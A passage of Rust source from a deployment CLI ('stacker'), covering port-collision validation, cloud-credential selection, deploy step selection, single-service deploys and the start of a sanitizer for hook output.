/// operation is attempted.
///
/// A service of the same name in both files is one service described twice, not a collision:
/// the merge dedupes by name and `merge_stacker_config_service` never materializes a
/// stacker.yml service the compose file already defines, so the shared host port keeps a
/// single owner at runtime.  Ports are therefore only compared between *different* service
/// names — comparing ports alone reported false collisions and blocked deploys whose
/// stacker.yml `services:` merely restate services the compose file already deploys.
fn validate_cross_source_port_collisions(
    config: &crate::cli::config_parser::StackerConfig,
    compose_path: &Path,
) -> Result<(), CliError> {
    // Collect host-port → service-name mapping from stacker.yml services (and app).
    let mut stacker_port_owners: std::collections::BTreeMap<String, String> =
        std::collections::BTreeMap::new();
    for svc in &config.services {
        for spec in &svc.ports {
            if let Some(port) = extract_host_port_from_string(spec) {
                stacker_port_owners
                    .entry(port)
                    .or_insert_with(|| svc.name.clone());
            }
        }
    }
    for spec in &config.app.ports {
        if let Some(port) = extract_host_port_from_string(spec) {
            stacker_port_owners
                .entry(port)
                .or_insert_with(|| "app".to_string());
        }
    }

    if stacker_port_owners.is_empty() {
        return Ok(());
    }

    // Parse the compose file and look for the same host ports.
    let raw = std::fs::read_to_string(compose_path)?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw)
        .map_err(|e| CliError::ConfigValidation(format!("Failed to parse compose file: {e}")))?;

    let root = match doc {
        serde_yaml::Value::Mapping(m) => m,
        _ => return Ok(()),
    };

    let services_key = serde_yaml::Value::String("services".to_string());
    let services = match root.get(&services_key) {
        Some(serde_yaml::Value::Mapping(m)) => m,
        _ => return Ok(()),
    };

    let mut collisions: Vec<String> = Vec::new();
    for (svc_key, svc_val) in services {
        let compose_svc = svc_key.as_str().unwrap_or("<unknown>");
        let svc_map = match svc_val {
            serde_yaml::Value::Mapping(m) => m,
            _ => continue,
        };
        let ports_key = serde_yaml::Value::String("ports".to_string());
        let Some(serde_yaml::Value::Sequence(ports)) = svc_map.get(&ports_key) else {
            continue;
        };
        for port in ports {
            if let Some(host_port) = extract_published_host_port(port) {
                if let Some(stacker_svc) = stacker_port_owners.get(&host_port) {
                    // Same service name in both sources = one service described
                    // twice (see the doc comment) — the port has a single owner.
                    if compose_svc.eq_ignore_ascii_case(stacker_svc) {
                        continue;
                    }
                    collisions.push(format!(
                        "port {} is used by '{}' in stacker.yml and '{}' in {}",
                        host_port,
                        stacker_svc,
                        compose_svc,
                        compose_path.display(),
                    ));
                }
            }
        }
    }

    if collisions.is_empty() {
        Ok(())
    } else {
        Err(CliError::ConfigValidation(format!(
            "Host-port collision between stacker.yml services and compose file — \
             both sources will be deployed together but share the same host port(s): {}. \
             Remove the duplicate service from one of the two files.",
            collisions.join("; ")
        )))
    }
}

fn compose_app_build_source(compose_path: &Path) -> Option<String> {
    let raw = std::fs::read_to_string(compose_path).ok()?;
    let doc: serde_yaml::Value = serde_yaml::from_str(&raw).ok()?;

    let root = match doc {
        serde_yaml::Value::Mapping(m) => m,
        _ => return None,
    };

    let services_key = serde_yaml::Value::String("services".to_string());
    let app_key = serde_yaml::Value::String("app".to_string());
    let build_key = serde_yaml::Value::String("build".to_string());
    let context_key = serde_yaml::Value::String("context".to_string());
    let dockerfile_key = serde_yaml::Value::String("dockerfile".to_string());

    let services = match root.get(&services_key) {
        Some(serde_yaml::Value::Mapping(m)) => m,
        _ => return None,
    };
    let app = match services.get(&app_key) {
        Some(serde_yaml::Value::Mapping(m)) => m,
        _ => return None,
    };
    let build = app.get(&build_key)?;

    let compose_dir = compose_path.parent().unwrap_or_else(|| Path::new("."));

    match build {
        serde_yaml::Value::String(context_str) => {
            let context_path = PathBuf::from(context_str);
            let context_abs = if context_path.is_absolute() {
                context_path
            } else {
                compose_dir.join(context_path)
            };
            let dockerfile_abs = context_abs.join("Dockerfile");
            Some(format!(
                "context={}, dockerfile={}",
                context_abs.display(),
                dockerfile_abs.display()
            ))
        }
        serde_yaml::Value::Mapping(build_map) => {
            let context_raw = build_map
                .get(&context_key)
                .and_then(|v| v.as_str())
                .unwrap_or(".");
            let dockerfile_raw = build_map
                .get(&dockerfile_key)
                .and_then(|v| v.as_str())
                .unwrap_or("Dockerfile");

            let context_path = PathBuf::from(context_raw);
            let context_abs = if context_path.is_absolute() {
                context_path
            } else {
                compose_dir.join(context_path)
            };

            let dockerfile_path = PathBuf::from(dockerfile_raw);
            let dockerfile_abs = if dockerfile_path.is_absolute() {
                dockerfile_path
            } else {
                context_abs.join(dockerfile_path)
            };

            Some(format!(
                "context={}, dockerfile={}",
                context_abs.display(),
                dockerfile_abs.display()
            ))
        }
        _ => None,
    }
}

fn build_troubleshoot_error_log(project_dir: &Path, reason: &str) -> String {
    let dockerfile_path = project_dir.join(OUTPUT_DIR).join("Dockerfile");
    let compose_path = project_dir.join(OUTPUT_DIR).join("docker-compose.yml");

    let dockerfile = std::fs::read_to_string(&dockerfile_path).unwrap_or_default();
    let compose = std::fs::read_to_string(&compose_path).unwrap_or_default();

    let dockerfile_snippet = if dockerfile.is_empty() {
        "(not found)".to_string()
    } else {
        dockerfile.chars().take(4000).collect()
    };

    let compose_snippet = if compose.is_empty() {
        "(not found)".to_string()
    } else {
        compose.chars().take(4000).collect()
    };

    format!(
        "Deploy error:\n{}\n\nGenerated Dockerfile (.stacker/Dockerfile):\n{}\n\nGenerated Compose (.stacker/docker-compose.yml):\n{}",
        reason, dockerfile_snippet, compose_snippet
    )
}

fn print_ai_deploy_help(project_dir: &Path, config_file: Option<&str>, err: &CliError) {
    let reason: String = match err {
        CliError::DeployFailed { reason, .. } => reason.clone(),
        // Transport errors were `DeployFailed` before the dedicated variant
        // existed; keep offering the same troubleshooting help for them.
        CliError::StackerUnreachable { .. } => err.to_string(),
        _ => return,
    };
    let reason = reason.as_str();

    eprintln!("\nTroubleshooting help:");

    let ai_config = match resolve_ai_from_env_or_config(project_dir, config_file) {
        Ok(cfg) => cfg,
        Err(load_err) => {
            eprintln!(
                "  Could not load AI config for troubleshooting: {}",
                load_err
            );
            for hint in fallback_troubleshooting_hints(reason) {
                eprintln!("  - {}", hint);
            }
            eprintln!(
                "  Tip: enable AI with stacker init --with-ai or set STACKER_AI_PROVIDER=ollama"
            );
            return;
        }
    };

    if !ai_config.enabled {
        eprintln!("  AI troubleshooting disabled (ai.enabled=false).");
        for hint in fallback_troubleshooting_hints(reason) {
            eprintln!("  - {}", hint);
        }
        eprintln!("  Tip: enable AI in stacker.yml if you want AI troubleshooting suggestions");
        return;
    }

    let error_log = build_troubleshoot_error_log(project_dir, reason);
    let ctx = PromptContext {
        project_type: None,
        files: vec![
            ".stacker/Dockerfile".to_string(),
            ".stacker/docker-compose.yml".to_string(),
        ],
        error_log: Some(error_log),
        current_config: None,
    };
    let (system, prompt) = build_prompt(AiTask::Troubleshoot, &ctx);

    if ai_config.provider == AiProviderType::Ollama {
        eprintln!("  AI suggestion (streaming from Ollama):");
        match ollama_complete_streaming(&ai_config, &prompt, &system) {
            Ok(answer) => {
                if answer.trim().is_empty() {
                    eprintln!("    (empty AI response)");
                }
                eprintln!();
            }
            Err(ai_err) => {
                eprintln!("  AI troubleshooting unavailable: {}", ai_err);
                for hint in fallback_troubleshooting_hints(reason) {
                    eprintln!("  - {}", hint);
                }
                eprintln!("  Tip: set STACKER_AI_PROVIDER=ollama and ensure Ollama is running");
            }
        }
        return;
    }

    eprintln!("  AI request in progress...");
    match create_provider(&ai_config).and_then(|provider| provider.complete(&prompt, &system)) {
        Ok(answer) => {
            eprintln!("  AI suggestion:");
            for line in answer.lines().take(20) {
                eprintln!("    {}", line);
            }
        }
        Err(ai_err) => {
            eprintln!("  AI troubleshooting unavailable: {}", ai_err);
            for hint in fallback_troubleshooting_hints(reason) {
                eprintln!("  - {}", hint);
            }
            eprintln!("  Tip: set STACKER_AI_PROVIDER=ollama and ensure Ollama is running");
        }
    }
}

/// Map a provider code string (as stored in CloudInfo.provider) to a `CloudProvider` enum.
///
/// Accepts both short codes ("htz", "do", "aws", "lo", "vu") and full names
/// ("hetzner", "digitalocean", "aws", "linode", "vultr").
fn cloud_provider_from_code(code: &str) -> Option<CloudProvider> {
    match code.to_lowercase().as_str() {
        "htz" | "hetzner" => Some(CloudProvider::Hetzner),
        "do" | "digitalocean" => Some(CloudProvider::Digitalocean),
        "aws" => Some(CloudProvider::Aws),
        "lo" | "linode" => Some(CloudProvider::Linode),
        "vu" | "vultr" => Some(CloudProvider::Vultr),
        _ => None,
    }
}

/// Interactively prompt the user to select a saved cloud credential when
/// no `deploy.cloud` section is present in stacker.yml.
///
/// - Fetches the list of saved clouds from the Stacker server.
/// - Presents an interactive `Select` menu with each cloud plus a
///   "Connect a new cloud provider" option at the end.
/// - Returns:
///   - `Ok(Some(cloud_info))` when the user picks an existing credential.
///   - `Ok(None)` when the user picks "Connect a new cloud provider".
///   - `Err(...)` on I/O or network errors.
fn prompt_select_cloud(
    base_url: &str,
    access_token: &str,
) -> Result<Option<stacker_client::CloudInfo>, CliError> {
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(|e| {
            CliError::ConfigValidation(format!("Failed to create async runtime: {}", e))
        })?;

    let clouds = rt.block_on(async {
        let client = StackerClient::new(&base_url, access_token);
        client.list_clouds().await
    })?;

    const CONNECT_NEW: &str = "→  Connect a new cloud provider";

    if clouds.is_empty() {
        eprintln!();
        eprintln!("  No saved cloud credentials found.");
        eprintln!("  To add cloud credentials, export your provider token and redeploy:");
        eprintln!("    {}   # Hetzner", cloud_env::provider_cli_example("htz"));
        eprintln!(
            "    {}   # DigitalOcean",
            cloud_env::provider_cli_example("do")
        );
        eprintln!("    {}  # AWS", cloud_env::provider_cli_example("aws"));
        eprintln!();
        return Err(CliError::CloudProviderMissing);
    }

    // Column widths for the interactive cloud selection menu.
    const CLOUD_ID_WIDTH: usize = 6;
    const CLOUD_NAME_WIDTH: usize = 24;

    let mut items: Vec<String> = clouds
        .iter()
        .map(|c| {
            format!(
                "{:<width_id$} {:<width_name$} ({})",
                c.id,
                c.name,
                c.provider,
                width_id = CLOUD_ID_WIDTH,
                width_name = CLOUD_NAME_WIDTH
            )
        })
        .collect();
    items.push(CONNECT_NEW.to_string());

    eprintln!();
    eprintln!("  No cloud provider configured in stacker.yml.");
    if cfg!(test) || !std::io::stdin().is_terminal() {
        eprintln!("  Non-interactive shell detected; skipping cloud credential prompt.");
        eprintln!("  Re-run with --key <name> or --key-id <id>, or configure deploy.cloud with `stacker config setup cloud`.");
        return Err(CliError::CloudProviderMissing);
    }
    eprintln!("  Select a saved cloud credential to use for this deployment:");
    eprintln!();

    let selection = dialoguer::Select::new()
        .with_prompt("Cloud credential")
        .items(&items)
        .default(0)
        .interact()
        .map_err(|e| CliError::ConfigValidation(format!("Selection error: {}", e)))?;

    if selection == clouds.len() {
        // User chose "Connect a new cloud provider"
        return Ok(None);
    }

    Ok(Some(clouds.into_iter().nth(selection).expect(
        "selection index should be within bounds of clouds vector",
    )))
}

fn active_stacker_base_url(creds: &StoredCredentials) -> String {
    if let Some(server_url) = creds.server_url.as_deref() {
        return crate::cli::install_runner::normalize_stacker_server_url(server_url);
    }
    if let Ok(server_url) = std::env::var("STACKER_URL") {
        if !server_url.trim().is_empty() {
            return crate::cli::install_runner::normalize_stacker_server_url(&server_url);
        }
    }
    stacker_client::DEFAULT_STACKER_URL.to_string()
}

fn cloud_config_from_info(cloud_info: &stacker_client::CloudInfo) -> Result<CloudConfig, CliError> {
    merge_cloud_config_from_info(None, cloud_info)
}

fn merge_cloud_config_from_info(
    existing: Option<&CloudConfig>,
    cloud_info: &stacker_client::CloudInfo,
) -> Result<CloudConfig, CliError> {
    let provider = cloud_provider_from_code(&cloud_info.provider).ok_or_else(|| {
        CliError::ConfigValidation(format!(
            "Unrecognised cloud provider '{}' for credential '{}'. Supported providers: hetzner (htz), digitalocean (do), aws, linode (lo), vultr (vu).",
            cloud_info.provider, cloud_info.name
        ))
    })?;

    Ok(CloudConfig {
        provider,
        orchestrator: existing
            .map(|cloud| cloud.orchestrator)
            .unwrap_or(CloudOrchestrator::Remote),
        region: existing.and_then(|cloud| cloud.region.clone()),
        size: existing.and_then(|cloud| cloud.size.clone()),
        install_image: existing.and_then(|cloud| cloud.install_image.clone()),
        remote_payload_file: existing.and_then(|cloud| cloud.remote_payload_file.clone()),
        ssh_key: existing.and_then(|cloud| cloud.ssh_key.clone()),
        key: Some(cloud_info.name.clone()),
        server: existing.and_then(|cloud| cloud.server.clone()),
        public_ports: existing
            .map(|cloud| cloud.public_ports.clone())
            .unwrap_or_default(),
    })
}

fn apply_cloud_cli_override(
    config: &mut StackerConfig,
    remote_overrides: &RemoteDeployOverrides,
    creds: &StoredCredentials,
) -> Result<(), CliError> {
    if remote_overrides.key_id.is_none() && remote_overrides.key_name.is_none() {
        return Ok(());
    }

    let base_url = active_stacker_base_url(creds);
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(|e| {
            CliError::ConfigValidation(format!("Failed to create async runtime: {}", e))
        })?;
    let client = StackerClient::new(&base_url, &creds.access_token);

    let cloud_info = if let Some(key_id) = remote_overrides.key_id {
        rt.block_on(client.get_cloud(key_id))?.ok_or_else(|| {
            CliError::ConfigValidation(format!("No saved cloud credential found with id {key_id}"))
        })?
    } else {
        let key_name = remote_overrides
            .key_name
            .as_deref()
            .expect("key_name checked above");
        rt.block_on(client.find_cloud_by_name(key_name))?
            .ok_or_else(|| {
                CliError::ConfigValidation(format!(
                    "No saved cloud credential found with name '{key_name}'"
                ))
            })?
    };

    eprintln!(
        "  Using cloud credential override: {} (id={}, provider={})",
        cloud_info.name, cloud_info.id, cloud_info.provider
    );
    config.deploy.target = DeployTarget::Cloud;
    config.deploy.cloud = Some(merge_cloud_config_from_info(
        config.deploy.cloud.as_ref(),
        &cloud_info,
    )?);
    Ok(())
}

/// One pipeline step of `stacker deploy`, selectable with `--only <step>` or
/// `--from <step>`.
///
/// Steps run in declaration order. Config load and deploy-target resolution
/// are structural prerequisites and always run; everything else is gated on
/// the selection. The remote deploy (`Deploy`) is intentionally one atomic
/// step: finer-grained resume inside it needs Install Service support (see
/// TODO.md "resumable deployments").
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum DeployStep {
    /// Credentials/SSH pre-checks and strategy validation (pipeline steps 3–4).
    Validate,
    /// Artifact generation into `.stacker/` (pipeline step 5).
    Generate,
    /// The `hooks.pre_build` script (pipeline step 6a).
    PreBuild,
    /// The deployment itself (pipeline step 6b) — atomic.
    Deploy,
    /// The `hooks.post_deploy` script (pipeline step 6c).
    PostDeploy,
}

impl DeployStep {
    /// Parse a CLI step name. Accepts `pre-build`/`pre_build` and
    /// `post-deploy`/`post_deploy` spellings; anything else is an error that
    /// lists the valid names (clear operator error, not a silent default).
    pub fn parse(value: &str) -> Result<Self, String> {
        match value.trim().to_ascii_lowercase().replace('_', "-").as_str() {
            "validate" => Ok(Self::Validate),
            "generate" => Ok(Self::Generate),
            "pre-build" | "prebuild" => Ok(Self::PreBuild),
            "deploy" => Ok(Self::Deploy),
            "post-deploy" | "postdeploy" => Ok(Self::PostDeploy),
            other => Err(format!(
                "unknown deploy step '{}' (valid steps: validate, generate, pre-build, deploy, post-deploy)",
                other
            )),
        }
    }

    /// Canonical kebab-case name (same spelling as the CLI flags).
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Validate => "validate",
            Self::Generate => "generate",
            Self::PreBuild => "pre-build",
            Self::Deploy => "deploy",
            Self::PostDeploy => "post-deploy",
        }
    }

    /// The step before this one in pipeline order (None for the first).
    pub fn prev(&self) -> Option<DeployStep> {
        match self {
            Self::Validate => None,
            Self::Generate => Some(Self::Validate),
            Self::PreBuild => Some(Self::Generate),
            Self::Deploy => Some(Self::PreBuild),
            Self::PostDeploy => Some(Self::Deploy),
        }
    }

    /// The step after this one in pipeline order (None when complete).
    pub fn next(&self) -> Option<DeployStep> {
        match self {
            Self::Validate => Some(Self::Generate),
            Self::Generate => Some(Self::PreBuild),
            Self::PreBuild => Some(Self::Deploy),
            Self::Deploy => Some(Self::PostDeploy),
            Self::PostDeploy => None,
        }
    }
}

/// Which pipeline steps `stacker deploy` runs — the `--only` / `--from`
/// selection. The default runs every step.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct StepSelection {
    only: Option<DeployStep>,
    from: Option<DeployStep>,
}

impl StepSelection {
    /// Every step (the default when neither flag is passed).
    pub fn all() -> Self {
        Self::default()
    }

    /// Build from raw `--only` / `--from` values. Both flags at once is a
    /// clear operator error (clap also conflicts them at the CLI layer).
    pub fn from_cli(only: Option<&str>, from: Option<&str>) -> Result<Self, String> {
        if only.is_some() && from.is_some() {
            return Err("--only and --from cannot be combined".to_string());
        }
        let only = only.map(DeployStep::parse).transpose()?;
        let from = from.map(DeployStep::parse).transpose()?;
        Ok(Self { only, from })
    }

    /// Whether `step` is part of this selection.
    pub fn runs(&self, step: DeployStep) -> bool {
        match (self.only, self.from) {
            (None, None) => true,
            (Some(only), None) => step == only,
            (None, Some(from)) => step >= from,
            // `from_cli` rejects the combination; keep the impl total anyway.
            (Some(_), Some(_)) => true,
        }
    }
}

/// `stacker deploy [--target local|cloud|server] [--file stacker.yml] [--dry-run] [--force-rebuild]`
/// `stacker deploy --project=myapp --target cloud --key devops --server bastion`
///
/// Generates Dockerfile + docker-compose from stacker.yml, then
/// deploys using the appropriate strategy (local, cloud, or server).
///
/// For remote cloud deploys, the CLI now goes through the Stacker server API
/// instead of calling User Service directly:
///   1. Resolves (or auto-creates) the project on the Stacker server
///   2. Looks up saved cloud credentials by provider (or passes env-var creds)
///   3. Looks up saved server by name (optional)
///   4. Calls `POST /project/{id}/deploy[/{cloud_id}]`
pub struct DeployCommand {
    /// Single-service surgical deploy: inject service from local compose and start only it.
    pub service: Option<String>,
    pub target: Option<String>,
    pub environment: Option<String>,
    pub file: Option<String>,
    pub dry_run: bool,
    pub force_rebuild: bool,
    /// Override project name (--project flag)
    pub project_name: Option<String>,
    /// Override cloud key name (--key flag)
    pub key_name: Option<String>,
    /// Override cloud key by ID (--key-id flag)
    pub key_id: Option<i32>,
    /// Override server name (--server flag)
    pub server_name: Option<String>,
    /// Existing-server onboarding flags (--server-host / --server-user /
    /// --server-ssh-key), so a server can be targeted without editing
    /// deploy.server in stacker.yml. See GH #213.
    pub server_host: Option<String>,
    pub server_user: Option<String>,
    pub server_ssh_key: Option<String>,
    /// Watch deployment progress until complete (--watch / --no-watch).
    /// `None` means "auto" (watch for cloud, health-check for local).
    pub watch: Option<bool>,
    /// Persist server details into stacker.yml after deploy (--lock).
    pub lock: bool,
    /// Skip smart server pre-check and lockfile hints; force fresh cloud provision (--force-new).
    pub force_new: bool,
    /// Container runtime: "runc" (default) or "kata" (--runtime).
    pub runtime: String,
    /// Generate a read-only deployment plan instead of applying changes.
    pub plan: bool,
    /// Revalidate and apply a previously generated plan fingerprint.
    pub apply_plan: Option<String>,
    /// Skip every shell hook regardless of provenance (--no-hooks).
    pub no_hooks: bool,
    /// Run hooks even when the stacker.yml is marketplace-generated
    /// (--allow-untrusted-hooks). No-op for user-authored files.
    pub allow_untrusted_hooks: bool,
    /// Send a terminal/desktop notification on deploy completion (--notify).
    pub notify: bool,
    /// Run only one pipeline step (--only <step>), e.g. `--only deploy`.
    pub only_step: Option<String>,
    /// Run from one pipeline step through the end (--from <step>), e.g.
    /// `--from deploy` re-runs the remote deploy without validate/generate.
    pub from_step: Option<String>,
}

impl DeployCommand {
    pub fn new(
        target: Option<String>,
        file: Option<String>,
        dry_run: bool,
        force_rebuild: bool,
    ) -> Self {
        Self {
            service: None,
            target,
            environment: None,
            file,
            dry_run,
            force_rebuild,
            project_name: None,
            key_name: None,
            key_id: None,
            server_name: None,
            server_host: None,
            server_user: None,
            server_ssh_key: None,
            watch: None,
            lock: false,
            force_new: false,
            runtime: "runc".to_string(),
            plan: false,
            apply_plan: None,
            no_hooks: false,
            allow_untrusted_hooks: false,
            notify: false,
            only_step: None,
            from_step: None,
        }
    }

    /// Builder method for --only / --from step selection.
    pub fn with_step_selection(
        mut self,
        only_step: Option<String>,
        from_step: Option<String>,
    ) -> Self {
        self.only_step = only_step;
        self.from_step = from_step;
        self
    }

    /// Builder method for --no-hooks / --allow-untrusted-hooks flags.
    pub fn with_hook_flags(mut self, no_hooks: bool, allow_untrusted_hooks: bool) -> Self {
        self.no_hooks = no_hooks;
        self.allow_untrusted_hooks = allow_untrusted_hooks;
        self
    }

    /// Builder method for --notify flag.
    pub fn with_notify(mut self, notify: bool) -> Self {
        self.notify = notify;
        self
    }

    /// Resolve the DeployCommand's hook flags into a [`HookPolicy`].
    pub fn hook_policy(&self) -> HookPolicy {
        HookPolicy {
            no_hooks: self.no_hooks,
            allow_untrusted: self.allow_untrusted_hooks,
        }
    }

    pub fn with_service(mut self, service: Option<String>) -> Self {
        self.service = service;
        self
    }

    pub fn with_environment(mut self, environment: Option<String>) -> Self {
        self.environment = environment;
        self
    }

    /// Builder method to set remote override flags from CLI args.
    pub fn with_remote_overrides(
        mut self,
        project: Option<String>,
        key: Option<String>,
        server: Option<String>,
    ) -> Self {
        self.project_name = project;
        self.key_name = key;
        self.server_name = server;
        self
    }

    /// Builder method for the existing-server onboarding flags
    /// (`--server-host`, `--server-user`, `--server-ssh-key`). Lets an existing
    /// server be targeted without editing `deploy.server` in stacker.yml.
    /// See GH #213.
    pub fn with_server_overrides(
        mut self,
        host: Option<String>,
        user: Option<String>,
        ssh_key: Option<String>,
    ) -> Self {
        self.server_host = host;
        self.server_user = user;
        self.server_ssh_key = ssh_key;
        self
    }

    /// Builder method to set cloud key ID from CLI `--key-id` flag.
    pub fn with_key_id(mut self, key_id: Option<i32>) -> Self {
        self.key_id = key_id;
        self
    }

    /// Builder method to set watch behaviour.
    /// `--watch` forces watch on; `--no-watch` forces it off.
    /// Neither flag → auto (cloud=watch, local=health-check).
    pub fn with_watch(mut self, watch: bool, no_watch: bool) -> Self {
        if no_watch {
            self.watch = Some(false);
        } else if watch {
            self.watch = Some(true);
        }
        // else remains None → auto
        self
    }

    /// Builder method to set lock behaviour (--lock flag).
    pub fn with_lock(mut self, lock: bool) -> Self {
        self.lock = lock;
        self
    }

    /// Builder method to set force-new behaviour (--force-new flag).
    pub fn with_force_new(mut self, force_new: bool) -> Self {
        self.force_new = force_new;
        self
    }

    /// Builder method to set container runtime (--runtime flag).
    pub fn with_runtime(mut self, runtime: String) -> Self {
        let rt = runtime.to_lowercase();
        if rt != "runc" && rt != "kata" {
            eprintln!(
                "Warning: unknown runtime '{}', defaulting to 'runc'",
                runtime
            );
            self.runtime = "runc".to_string();
        } else {
            self.runtime = rt;
        }
        self
    }

    pub fn with_plan(mut self, plan: bool) -> Self {
        self.plan = plan;
        self
    }

    pub fn with_apply_plan(mut self, apply_plan: Option<String>) -> Self {
        self.apply_plan = apply_plan;
        self
    }

    /// Surgical single-service deploy: read local compose, inject the named service into the
    /// remote deployment's compose, and start only that container.
    fn deploy_single_service(&self, service: &str) -> Result<(), Box<dyn std::error::Error>> {
        use crate::cli::stacker_client::AgentEnqueueRequest;
        use crate::console::commands::cli::agent::{
            resolve_deployment_hash, resolve_registry_auth_for_agent_deploy, run_agent_command,
        };

        let project_dir = std::env::current_dir()?;

        // Load stacker config once — used for compose path, proxy config, and app registration.
        let stacker_config_path = project_dir.join(DEFAULT_CONFIG_FILE);
        let stacker_config: Option<StackerConfig> = if stacker_config_path.exists() {
            Some(StackerConfig::from_file(&stacker_config_path)?)
        } else {
            None
        };

        // Find compose file: prefer deploy.compose_file from stacker.yml, else default.
        let compose_path = stacker_config
            .as_ref()
            .and_then(|c| {
                c.deploy
                    .compose_file
                    .as_deref()
                    .map(|f| project_dir.join(f))
            })
            .unwrap_or_else(|| project_dir.join("docker-compose.yml"));

        if !compose_path.exists() {
            return Err(Box::new(CliError::ConfigValidation(format!(
                "Compose file not found: {}",
                compose_path.display()
            ))));
        }

        let compose_content = std::fs::read_to_string(&compose_path)?;

        // Verify the named service exists in the local compose.
        let mut compose_doc: serde_yaml::Value = serde_yaml::from_str(&compose_content)
            .map_err(|e| CliError::ConfigValidation(format!("Invalid compose file: {}", e)))?;
        let services_exist = compose_doc
            .get("services")
            .and_then(|s| s.as_mapping())
            .map(|m| m.contains_key(serde_yaml::Value::String(service.to_string())))
            .unwrap_or(false);
        if !services_exist {
            return Err(Box::new(CliError::ConfigValidation(format!(
                "Service '{}' not found in {}",
                service,
                compose_path.display()
            ))));
        }

        // Extract the image for the named service (needed for app registration).
        let image = compose_doc
            .get("services")
            .and_then(|s| s.get(service))
            .and_then(|svc| svc.get("image"))
            .and_then(|v| v.as_str())
            .unwrap_or("unknown")
            .to_string();

        // Auto-inject default_network when the service is an NginxProxyManager upstream.
        let compose_content = if let Some(ref cfg) = stacker_config {
            if crate::cli::compose_service_sync::inject_npm_proxy_network(
                &mut compose_doc,
                service,
                &cfg.proxy,
            ) {
                crate::helpers::compose_yaml::quote_port_entries(&serde_yaml::to_string(
                    &compose_doc,
                )?)
            } else {
                compose_content
            }
        } else {
            compose_content
        };

        let ctx = crate::cli::runtime::CliRuntime::new("deploy")?;
        let hash = resolve_deployment_hash(&None, &ctx)?;

        let params = crate::forms::status_panel::DeployAppCommandRequest {
            app_code: service.to_string(),
            compose_content: Some(compose_content),
            image: None,
            env_vars: None,
            pull: true,
            force_recreate: false,
            force_config_overwrite: false,
            runtime: self.runtime.clone(),
            registry_auth: resolve_registry_auth_for_agent_deploy(&project_dir),
            config_files: None,
        };

        let request = AgentEnqueueRequest::new(&hash, "deploy_app")
            .with_parameters(&params)
            .map_err(|e| CliError::ConfigValidation(format!("Invalid parameters: {}", e)))?
            .with_timeout(300);

        let info = run_agent_command(&ctx, &request, &format!("Deploying {}", service), 300)?;
        if let Some(output) = info.result.as_ref().and_then(|r| r.as_str()) {
            if !output.is_empty() {
                println!("{}", output);
            }
        }

        // Register the service as a tracked app in the project.
        let config_path = project_dir.join(DEFAULT_CONFIG_FILE);
        if config_path.exists() {
            if let Ok(cfg) = StackerConfig::from_file(&config_path)
                .and_then(|c| c.with_resolved_deploy_target(None))
            {
                if let Some(project_name) = cfg.project.identity.as_deref() {
                    let registered = ctx.block_on(async {
                        let project = ctx.client.find_project_by_name(project_name).await?;
                        if let Some(proj) = project {
                            ctx.client
                                .upsert_project_app(
                                    proj.id,
                                    &crate::cli::stacker_client::ProjectAppRegistrationRequest {
                                        code: service.to_string(),
                                        name: Some(service.to_string()),
                                        image: image.clone(),
                                        env: None,
                                        ports: None,
                                        volumes: None,
                                        depends_on: None,
                                        enabled: Some(true),
                                        deploy_order: None,
                                        deployment_hash: Some(hash.clone()),
                                    },
                                )
                                .await?;
                        }
                        Ok::<_, CliError>(())
                    });
                    if let Err(e) = registered {
                        eprintln!(
                            "Warning: deployed successfully but app registration failed: {}",
                            e
                        );
                    }
                }
            }
        }

        println!("Service '{}' deployed.", service);
        Ok(())
    }
}

/// Parse a deploy target string into `DeployTarget`.
#[cfg(test)]
fn parse_deploy_target(s: &str) -> Result<DeployTarget, CliError> {
    let json = format!("\"{}\"", s.to_lowercase());
    serde_json::from_str::<DeployTarget>(&json).map_err(|_| {
        CliError::ConfigValidation(format!(
            "Unknown deploy target '{}'. Valid targets: local, cloud, server",
            s
        ))
    })
}

/// Override values from CLI flags for remote cloud deploys.
#[derive(Debug, Clone, Default)]
pub struct RemoteDeployOverrides {
    pub project_name: Option<String>,
    pub key_name: Option<String>,
    pub key_id: Option<i32>,
    pub server_name: Option<String>,
    /// Existing-server onboarding from the command line (`--server-host`,
    /// `--server-user`, `--server-ssh-key`) so an existing server can be
    /// targeted without editing `deploy.server` in stacker.yml. See GH #213.
    pub server_host: Option<String>,
    pub server_user: Option<String>,
    pub server_ssh_key: Option<String>,
}

const HOOK_TIMEOUT: Duration = Duration::from_secs(300);

/// Maximum bytes of hook stdout/stderr we relay to the terminal before
/// truncating. Set at 1 MiB — comfortable for normal build output, small
/// enough that a hostile hook can't blank the terminal / flood the pager /
/// OOM the CLI. See audit M4.
pub(crate) const HOOK_OUTPUT_MAX_BYTES: usize = 1_048_576;

/// Suffix appended when `sanitize_hook_output` truncates. Users see this in
/// their terminal; tests match on it verbatim. Keep it stable.
pub(crate) const HOOK_OUTPUT_TRUNCATION_MARKER: &str =
    "\n[stacker: hook output truncated to 1 MiB]";

/// Strip terminal control sequences and cap length before we relay hook
/// stdout/stderr to the user's terminal.
///
/// Attack surface (audit M4 + M5):
///   * ANSI CSI (`ESC [ … final`) — cursor jumps, screen erase, colours.
///   * ANSI OSC (`ESC ] … BEL` or `ESC ] … ESC \`) — set window title,
///     hyperlink smuggling.
///   * Single-char / two-byte ESC sequences (`ESC c`, `ESC 7`, etc.).
///   * BEL / audible bell — harmless individually, but common in the
///     tail of OSC sequences and worth dropping as a defensive measure.
///
/// This is intentionally hand-rolled — no crate dependency for what
/// amounts to a few hundred lines of state machine.
pub(crate) fn sanitize_hook_output(raw: &str) -> String {
    let stripped = strip_ansi_sequences(raw);
    if stripped.len() <= HOOK_OUTPUT_MAX_BYTES {
        return stripped;
    }
    // Truncate at a UTF-8 char boundary at or below the cap.
    let mut cutoff = HOOK_OUTPUT_MAX_BYTES;
    while cutoff > 0 && !stripped.is_char_boundary(cutoff) {
        cutoff -= 1;
    }
    let mut out = String::with_capacity(cutoff + HOOK_OUTPUT_TRUNCATION_MARKER.len());
    out.push_str(&stripped[..cutoff]);
    out.push_str(HOOK_OUTPUT_TRUNCATION_MARKER);
    out
}

fn strip_ansi_sequences(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let bytes = raw.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        // Drop stray BEL — commonly used as OSC terminator; on its own
